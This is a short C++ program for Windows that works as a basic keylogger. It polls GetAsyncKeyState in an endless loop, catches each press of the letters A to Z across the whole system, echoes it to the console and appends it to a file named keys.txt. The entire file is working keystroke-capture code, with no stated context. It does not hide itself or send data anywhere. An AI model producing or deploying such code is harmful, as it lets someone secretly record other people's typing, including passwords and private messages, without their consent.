
#include <iostream>
#include <windows.h>
#include <fstream>
using namespace std;
int main()
{
    bool wasPress[26] = {false};

    ofstream MyFile("keys.txt", ios::app);
    if (!MyFile.is_open())
    {
        cout << "File Error!";
        return 1;
    }
    while (true)
    {
        for (char key = 'A'; key <= 'Z'; key++)
        {
            int index = key - 'A';

            bool isPress = GetAsyncKeyState(key) & 0x8000;

            if (isPress && !wasPress[index])
            {
                cout << "Key Pressed: " << key << endl;
                MyFile << key;
                MyFile.flush();
            }

            wasPress[index] = isPress;
        }

        Sleep(10);
    }

    MyFile.close();
    return 0;
}
